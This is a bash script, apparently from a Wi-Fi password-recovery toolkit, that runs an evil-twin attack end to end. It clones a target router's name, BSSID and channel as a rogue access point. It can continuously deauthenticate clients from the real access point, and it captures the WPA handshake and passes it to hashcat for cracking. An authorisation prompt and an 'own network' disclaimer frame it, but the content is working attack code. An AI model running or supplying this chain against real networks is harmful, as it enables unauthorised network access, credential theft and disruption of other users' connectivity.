#!/usr/bin/env bash
#
# hotspot.sh — local Wi-Fi password recovery, FAKE-HOTSPOT (evil-twin) method.
#
# FOR RECOVERING THE PASSWORD OF A NETWORK YOU OWN / ARE AUTHORISED TO TEST.
# See README.md. The simpler deauth alternative is ./air-recover.sh.
#
# How it gets a handshake:
#   Stands up a twin access point that clones your router's ESSID, BSSID and
#   channel with airbase-ng. When one of YOUR connected devices tries to
#   associate with the twin, it starts the WPA handshake; the client's reply
#   carries a MIC derived from the real password and is crackable offline.
#   A device must actually try to join the twin:
#     * 2 adapters (best): set DEAUTH_IFACE=wlan1 — it deauths the real AP
#       continuously while this adapter hosts the twin, so devices roam over.
#     * 1 adapter: toggle Wi-Fi off/on on a phone, or let it roam when the twin
#       is the stronger signal.
#
# Flow: monitor mode -> scan top 10 -> pick -> twin AP + capture
#       -> [yes] convert to .hc22000 -> [yes] crack (choose an attack strategy)
#
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=lib.sh
source "$HERE/lib.sh"

IFACE="${1:-$IFACE}"
DEAUTH_COUNT="${DEAUTH_COUNT:-10}"       # deauth packets per round (needs DEAUTH_IFACE)
AIRBASE_ENC="${AIRBASE_ENC:-4}"          # airbase-ng -Z value: advertise WPA2 (CCMP) in beacons

trap cleanup EXIT
trap 'exit 130' INT TERM

need sudo airmon-ng airodump-ng airbase-ng aireplay-ng hcxpcapngtool hashcat
[[ -e "/sys/class/net/$IFACE" ]] || die "interface not found: $IFACE"
[[ -z "$DEAUTH_IFACE" || -e "/sys/class/net/$DEAUTH_IFACE" ]] || die "DEAUTH_IFACE not found: $DEAUTH_IFACE"

confirm_authorised

log "Enabling monitor mode on $IFACE..."
sudo airmon-ng check kill >/dev/null 2>&1 || true
MON_IFACE="$(start_monitor "$IFACE")"
log "AP / capture interface: $MON_IFACE"

scan_and_select

if [[ -n "$DEAUTH_IFACE" ]]; then
    DEAUTH_MON="$(start_monitor "$DEAUTH_IFACE")"
    log "Deauth interface: $DEAUTH_MON"
fi

[[ "$ESSID" == "<hidden>" ]] && die "cannot build an evil-twin for a hidden network without its name — \
rerun and let the de-cloak step reveal it (reconnect a device so the name leaks), or use ./air-recover.sh which works by BSSID."

log "Starting twin AP for '$ESSID' ($BSSID, ch $CHANNEL)..."
sudo airbase-ng -e "$ESSID" -a "$BSSID" -c "$CHANNEL" -Z "$AIRBASE_ENC" "$MON_IFACE" >/dev/null 2>&1 &
PIDS+=("$!")
countdown 3 "Starting twin AP"

sudo airodump-ng --bssid "$BSSID" --channel "$CHANNEL" \
    --write "$CAP" --output-format pcap "$MON_IFACE" >/dev/null 2>&1 &
PIDS+=("$!")
countdown 2 "Starting capture"

GOT=0
for ((r=1; r<=CAP_ROUNDS; r++)); do
    log "Round $r/$CAP_ROUNDS — waiting for a device to hit the twin..."
    [[ -n "$DEAUTH_MON" ]] && \
        sudo aireplay-ng --deauth "$DEAUTH_COUNT" -a "$BSSID" "$DEAUTH_MON" >/dev/null 2>&1 || true
    countdown "$ROUND_SECS" "Waiting for a device to join the twin"
    latest="$(ls -t "$CAP"-*.cap 2>/dev/null | head -1 || true)"
    if [[ -n "$latest" ]] && have_handshake "$latest"; then GOT=1; PCAP="$latest"; break; fi
done
[[ "$GOT" -eq 1 ]] || die "no handshake — make a device try to join '$ESSID' (toggle its Wi-Fi), or set DEAUTH_IFACE for a 2nd adapter, then retry"
log "Handshake captured: $PCAP"

convert_gate || exit 0
crack_gate
log "Done. Files in: $SESSION"
